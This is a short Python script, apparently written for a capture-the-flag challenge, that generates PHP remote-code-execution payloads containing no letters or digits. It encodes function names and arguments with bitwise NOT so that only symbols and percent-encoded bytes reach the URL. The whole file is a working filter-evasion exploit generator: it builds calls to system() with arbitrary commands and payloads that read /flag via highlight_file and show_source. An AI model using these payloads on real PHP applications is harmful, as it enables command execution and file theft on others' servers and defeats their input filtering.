# -*- coding: utf-8 -*-
"""无字母数字 PHP RCE payload 生成：用 ~(bitwise NOT) 编码字符串，最终 URL 里只含符号和 %XX 字节。"""


def not_enc(s):
    out = []
    for ch in s:
        b = (~ord(ch)) & 0xFF
        out.append("%%%02x" % b)
    return "".join(out)


def payload_call(func, arg=None):
    if arg is None:
        return "$_=(~'%s');$_();" % not_enc(func)
    return "$_=(~'%s');$__=(~'%s');$_($__);" % (not_enc(func), not_enc(arg))


def gen_candidates(cmd):
    out = [payload_call("system", cmd)]
    if "/flag" not in cmd:
        out.append(payload_call("system", "cat /flag"))
    out.append(payload_call("highlight_file", "/flag"))
    out.append(payload_call("show_source", "/flag"))
    return out
